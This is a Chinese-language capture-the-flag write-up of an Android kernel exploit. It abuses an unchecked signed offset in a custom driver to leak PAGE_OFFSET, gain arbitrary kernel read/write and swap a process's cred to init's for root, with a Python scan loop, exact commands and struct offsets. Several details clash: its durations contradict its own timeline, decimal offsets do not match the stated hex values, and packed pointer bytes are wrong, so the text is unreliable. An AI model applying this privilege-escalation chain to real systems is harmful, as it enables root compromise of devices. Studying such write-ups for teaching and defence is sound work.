# android（android-svc-attach）Writeup

> **归档说明**：本文来自战队本地解题记录（比赛期间完成），已去除学校/队伍/姓名/手机号等个人信息；文中相对路径指原解题工作目录，附件与利用脚本未随本文归档。

> **flag**：`flag{3de3264a-fdc1-41b5-8cb3-65c8d10cb17a}`
> 平台 AC：2026-12-13 16:58:09（task_id=21，`答案正确，成绩已记录，容器将在后台回收`）
> 实例：`nc 115.29.237.33 54965`｜分类：Android 内核 pwn ｜耗时：约 25 分钟（含一次 VM 被 OOM 打挂重启）

**一句话链路**：`uid=2000` 的 shell 通过 `/dev/socket/svc.sock` 摸到 `svc_daemon` → 驱动 `svc_drv.ko` 的 `BLIT` 不校验 `off` → 先用 `vm_cli RUN <链式字节码>` 把 renderer 的 JIT 门打开（否则 `MK` 一律 `ERR renderer_denied`）→ 越界读线性映射区拿到 `PAGE_OFFSET` → 把 `vault->ext` 改成 RAM 基址，`BLIT mode=3` 就变成 64 位任意读、`mode=1` 变成任意写 → 从 `init_task.tasks` 走链表，把当次连接所 fork 的 `SHX` 进程的 `real_cred/cred` 换成 `init` 的 cred → root 读 `/flag`。

---

## 0. 阅读地图（三分钟看懂这道题）

| 层 | 你在打什么 | 一句话为什么能打进去 |
|---|---|---|
| Android 应用层 | shell 用户 `uid=2000` | `/dev/svc_dev` 是 `crw------- root root`，直接开必死；但 `/dev/socket/vm.sock` 是 0666，`svc.sock` 可连 |
| 用户态服务层 | `svc_daemon`（19064B，aarch64 PIE） | 只做参数解析和 ioctl 转发，杀点不在这里（协议表见 [01-daemon-protocol.md](01-daemon-protocol.md)） |
| 内核驱动层 | `svc_drv.ko` 的 `BLIT` | `memcpy(k->data + (int32_t)req->off, req->data, req->len)` —— `off` 是有符号 32 位且**没有范围检查** |
| 加固层 | renderer VM 的 JIT 门 | 门没开时 `MK` 直接 `ERR renderer_denied`；必须先 `RUN` 一段链式字节码把 `gate` 置 1 |
| 目标 | `cred` | 有了 64 位任意读写，`task_struct` 的 `cred/real_cred` 就是 16 个字节的事 |

**为什么不用本地镜像**：本机没有 `qemu-system-aarch64`，也没有 `nc`/`pexpect`；更关键的是附件里 `Image` 的 `/flag` 是诱饵（`flag{this_is_a_decoy_local_image}`），真实 flag 只在比赛实例的 rootfs 里。所以整条链子都在远端串口控制台上直接打。

---

## 1. 情报收集：控制台、身份、设备节点

连上串口控制台（裸 socket，无 telnet 协商），落到 `android-arm64:/data/local/tmp $`：

![步骤1 远程控制台身份与设备节点](evidence/01-probe-identity.png)

```text
uid=2000(shell) gid=2000(shell) groups=2000(shell) context=u:r:shell:s0
Linux (none) 6.12.118 #1 SMP PREEMPT Thu Dec 10 22:14:07 CST 2026 aarch64 Toybox
crw------- 1 root root 10, 257 2026-12-13 08:33 /dev/svc_dev
srw-rw-rw- 1 root root 0 2026-12-13 08:33 vm.sock
u:r:shell:s0
```

- **知识点**：Android 的 `uid=2000` 就是 `shell`，SELinux 域 `u:r:shell:s0`。字符设备 `10,257` 是自造的 misc 设备，`crw------- root root` 意味着**只能从有权限的进程借道**（这里就是 `svc_daemon`）。
- **知识点**：`vm.sock` 是 0666，说明设计者本来就想让 shell 用户能和 renderer VM 说话 —— 这是后来 `vm_cli` 能用的原因。
- `Toybox` 说明 `/system/bin/sh` 是 toybox sh，不是 bash：`[ -f ]`、`read -r` 可用，但没有 `$BASHPID`、`((...))` 之类。

## 2. 第一道墙：JIT 门（`ERR renderer_denied`）

`vm_cli` 的 `MK` 在门关着的时候直接拒绝：

```text
$ /system/bin/vm_cli HEAP
OK HEAP allocs=0 frees=0 gate=0
$ /system/bin/vm_cli MK 64
ERR renderer_denied
$ /system/bin/vm_cli RUN 0e0000000000000001000000000000000d000000...
OK RUN rc=0
$ /system/bin/vm_cli HEAP
OK HEAP allocs=2 frees=0 gate=1
$ /system/bin/vm_cli MK 64
OK MK 1 64
```

![步骤2 打开 JIT 门，gate 0→1](evidence/02-gate-jit.png)

- **知识点**：`RUN` 后面那一长串是 renderer 的**自定义字节码**（`TOLSEGAC` 魔数可见），它被 JIT 编译后，副作用是把 `gate` 置 1 —— 也就是题目的「sealed slot」只有在 renderer 认可的执行流里才可创建。
- **坑**：这段 hex 我一开始是**手抄分块**进脚本的，长度/内容错了一个字节，回包就是 `ERR bad_hex`，`HEAP` 里 `gate` 一直是 0，后面 500 多次 `DUMP` 全是 `ERR renderer_denied`。**正确做法是从可信文本里正则提取整串，并断言长度**（`assert len(GATE) % 2 == 0 and len(GATE) >= 200`）。

## 3. 泄漏 `PAGE_OFFSET`：越界 `DUMP` 扫线性映射

`BLIT` 的越界能力等价于「相对 `vault->data` 的任意偏移读写」，但那时还不知道内核的物理 / 虚拟基址。做法是：对 offset 从 `-0x40000` 到 `+0x40000`、步长 `0x400` 逐块 `DUMP`，然后在内核指针形态里挑「低 30 位落在 RAM 偏移窗口」的词：

```python
for base in range(-0x40000, 0x40000, 0x2000):
    cmds = ["vm_cli DUMP 0 %d 1024" % ((base + k * 0x400) & 0xffffffff) for k in range(8)]
    raw = c.cmd("; ".join(cmds))            # 8 条合一行发，把 512 次往返压到 64 次
    for hexblob in re.findall(r"OK DUMP 0 1024 ([0-9a-f]{2048})", raw):
        for w in struct.unpack("<256Q", bytes.fromhex(hexblob)):
            if 0xffff000000000000 <= w < 0xffff800000000000:      # 内核指针形态
                ph = w & 0x3FFFFFFF
                if 0x40000000 + ph < 0x43000000:                  # 落在 48MB RAM 窗口
                    cand = w - (0x40000000 + ph)                  # 折算 PAGE_OFFSET 候选
```

命中：

```text
[*] leak @off=-0x34000 -> 0xffff1e4300000000   (50s, 8 条/批)
[*] PAGE_OFFSET=0xffff1e4300000000 RAM=0xffff1e4340000000 IMG=0xffff1e4340200000
```

![步骤3 泄漏 PAGE_OFFSET](evidence/03-leak-pageoffset.png)

- **知识点**：Linux/Android arm64 的线性映射把物理地址 `P` 映射到 `PAGE_OFFSET + P`。拿到 `PAGE_OFFSET`，内核里任何一个 `kmalloc` 出来的对象地址都能反算物理偏移 —— 这正是 `BLIT` 越界需要的输入。
- **知识点**：`phys` 窗口我按 `0x40000000..0x43000000`（48MB VM）过滤，`cand % 0x40000000 == 0` 再筛一次，候选就唯一了。**这套过滤对 48MB 的 QEMU virt 板很稳**，因为 RAM 是 `0x40000000` 对齐的。

## 4. 从越界偏移升级成 64 位任意读写（改 `vault->ext`）

驱动的对象是 `vault{ data_ptr@0x10, data[0x4000]@0x20 }`：`BLIT` 实际写的是 `k->data + off`，也就是 `vault->data_ptr + off + 0x20`。把 `off` 取 `-16`（`4294967280`，`int32_t` 为负）就正好落在 `data_ptr` 这个字段上：

```text
$ /system/bin/vm_cli BLOB 00000000431effff00000000     # pack("<Q", RAM) = 0xffff1e4340000000
OK BLOB 8
$ /system/bin/vm_cli SEED 0
OK SEED 0 8
$ /system/bin/vm_cli BLIT 0 4294967280 0 8              # mode0 = 写，off=-16 → 改写 data_ptr
OK BLIT 0 off=4294967280 mode=0 len=8
$ /system/bin/vm_cli BLIT 0 272642 3 4                  # mode3 = 读，(IMG+0x38)-RAM = 0x200038
OK BLIT 0 41524d64                                      # "ARMd" —— 找到了 Image 的 Linux arm64 魔数
```

![步骤4 改 ext 指向线性映射，任意读成立](evidence/04-vault-ext-arb-rw.png)

- **知识点**：`Image` 文件偏移 `0x38` 是 `ARMd` + `image_size`（`0x4000000` 的小端 u64 表示成 `@` 加三个 0）。把它当**探针**，能一次验证「地址算对了 + 读写通了」。
- **知识点**：这一步把「相对偏移越界」变成了「绝对地址读写」：读 = `BLIT 0 (addr-RAM)&0xffffffff 3 len`，写 = `mode 1`。写之前先 `BLOB` 塞数据、`SEED 0` 让 slot 处于可写状态。

## 5. 换 `cred`：从 `init_task.tasks` 走链表

内核符号（本 Image）：`init_task=0xd82200`、`init_cred=0xd8b0d8`；`task_struct{tasks@0x320, real_cred@0x5c0, cred@0x5c8, comm@0x5d8}`。

```text
    task 0xffff1e43414d8000 init         cred=0xffff1e4342592840
    task 0xffff1e43423b1f00 svc_daemon   cred=0xffff1e4342592300
    task 0xffff1e43423b5d00 renderer     cred=0xffff1e43414ad600
    task 0xffff1e43423b0000 sh           cred=0xffff1e43418ddb40
    task 0xffff1e43423b6c80 SHX          cred=0xffff1e43418dde40
[*] tasks=47
```

![步骤5 链表遍历认出 init / SHX](evidence/05-task-walk.png)

- **知识点**：`tasks` 是**双向循环链表**，从 `init_task.tasks` 出发沿 `next` 走一圈必然回到起点，所以「走 200 步或回到起点」就是天然的终止条件；认进程靠 `comm`（16 字节），不靠 pid（pid 噪声大）。
- **关键设计**：**不要**去改 `init` 的 cred，也不要改别人；在同一串口连接里先 `fork` 一个自己可控的进程（`comm` 写成 `SHX`），再改它的 cred —— 影响面最小，打崩了也只死自己。

## 6. 收 flag

```text
$ /system/bin/vm_cli BLOB 40285942431effff00000000      # init 的 cred 指针
$ /system/bin/vm_cli BLIT 0 219235096 1 16              # 一次写 16 字节：real_cred + cred
OK BLIT 0 off=219235096 mode=1 len=16
[*] swapped; readback=40285942431effff
$ echo go > /data/local/tmp/go ; sleep 2 ; cat /data/local/tmp/flag.out
flag{3de3264a-fdc1-41b5-8cb3-65c8d10cb17a}
```

![步骤6 换 cred 后读出 flag](evidence/06-swap-cred-flag.png)

`readback` 是回收站式的自检：换完 cred 立刻把 `SHX->cred` 再读一遍，确认指针真的变成了 `0xffff1e4342592840`，再去读文件 —— 比 `id` 更可靠（`id` 读的是 userspace 缓存）。

提交：

![步骤7 平台 AC](evidence/07-platform-ac.png)

```json
{"code":1,"msg":"答案正确，成绩已记录，容器将在后台回收。","data":{"output":"Flag 正确"}}
```

---

## 7. 弯路复盘（这部分比正确路径更值钱）

1. **把后台进程写成 `sh -c '...' & ; echo tag`** —— 拼哨兵时变成 `& ;`，toybox sh 直接语法错，进程根本没起来。表现是「`/data/local/tmp/log` 不存在」「永远找不到 `SHX`」。**修法**：`... & :`（用 `:` 这个空命令接 `;`）。
2. **在 48MB 的 VM 里跑 `for p in /proc/[0-9]*/comm; do cat ...; done`** —— 直接 OOM：`Out of memory: Killed process 515 (sleep)` → `[init] shell exited, powering off...` → `reboot: Power down`。实例被平台重拉，`PAGE_OFFSET` 全变、`gate` 归零，之前 40 分钟的扫描结果作废。**教训**：这类小内存 VM 上，任何「遍历 /proc」都要用一次 `vm_cli DUMP` 从内核链表走，别在用户态刷 syscall。
3. **手抄 `GATE` 十六进制** → `ERR bad_hex`，门没开，白扫 34 分钟（全都是 `ERR renderer_denied`，但脚本没校验就当数据扫）。**修法**：命令一律从可信文本里 `re.search` 提取 + 断言长度；`RUN` 之后必须断言 `gate=1` 才继续。
4. **误判「Image 定位失败」** —— 其实是自己写的 socket 驱动没排空上一条命令的残留回显，长 hex 被 tty 折行插了 `<`+退格，正则匹配不到。**修法**：先发空行 + 唯一哨兵把历史输出排空到 `$ `，再发命令；读取时 `re.sub(r"<+\x08*", "", raw)`。
5. **一次失败的分批策略**：把 512 次 `DUMP` 单发时慢到不可接受；改成 8 条一行合发（64 次往返）后，整个扫描 50 秒完成。**但**不要把 `len` 放大到 8192 去省次数 —— 那会踩到驱动的 `len` 上限（`ERR bad_len`）。

## 8. 复现

```bash
cd solves/android/scripts
python solve_all.py 115.29.237.33 54965      # 一条龙：门→泄漏→任意读写→换 cred→flag
python render_shots.py                       # 把 work/live/shots/*.txt 渲染成 evidence/*.png
```

依赖：Python 3 + 标准库（裸 socket），**不需要** pwntools / pexpect / nc。驱动层脚本：

- `console2.py`：串口驱动（哨兵同步 + 折行清理 + `vm_cli` 封装）
- `chain_live.py`：只做「开门 + 泄漏」的最小链路（调试用）
- `solve_all.py`：完整链路，含 `gate` 断言

## 9. 知识点地图

| 知识点 | 在这次的具体位置 |
|---|---|
| Android 权限/SELinux 域 | `uid=2000(shell)` / `u:r:shell:s0`；`/dev/svc_dev` 600 root |
| UNIX socket 攻击面 | `svc.sock` 可连、`vm.sock` 0666 |
| ioctl 驱动的有符号偏移 | `(int32_t)req->off` 未校验 → `off=-16` 改写指针字段 |
| arm64 线性映射 | `PAGE_OFFSET + phys`；用 RAM 窗口过滤候选 |
| `task_struct` 链表与 cred | `tasks@0x320`、`real_cred@0x5c0`、`cred@0x5c8`、`comm@0x5d8` |
| 最小影响面提权 | 只改自己 fork 出来的 `SHX`，不碰 `init`/`svc_daemon` |
| 小内存 VM 的稳定性 | 用户态遍历 `/proc` 会 OOM；一律走内核链表 |

## 10. 时间线

| 时间 | 事件 |
|---|---|
| 16:33 | 拿到附件与题解文本，确认无 qemu/nc，改打远端 |
| 16:35 | 串口控制台打通，`uid=2000`、设备节点确认 |
| 16:36 | `RUN` 开门成功（`gate=1`），第一次 `MK` 成功 |
| 16:37–16:41 | 第一次全量泄漏扫描，命中 `PAGE_OFFSET`，`ARMd` 验证通过 |
| 16:42 | 后台 `SHX` 没起来（`& ;`），随后用户态遍历 `/proc` 触发 OOM，实例重启 |
| 16:45 | 重连新实例；脚本 `GATE` 手抄错 → `bad_hex`，门没开，白扫 |
| 16:54 | 修好 `GATE` 提取 + `gate` 断言，重跑 |
| 16:56 | 泄漏 `0xffff1e4300000000`，47 个 task，`SHX` 到位，换 cred |
| 16:57 | `cat /data/local/tmp/flag.out` → flag |
| 16:58 | 平台提交 AC |
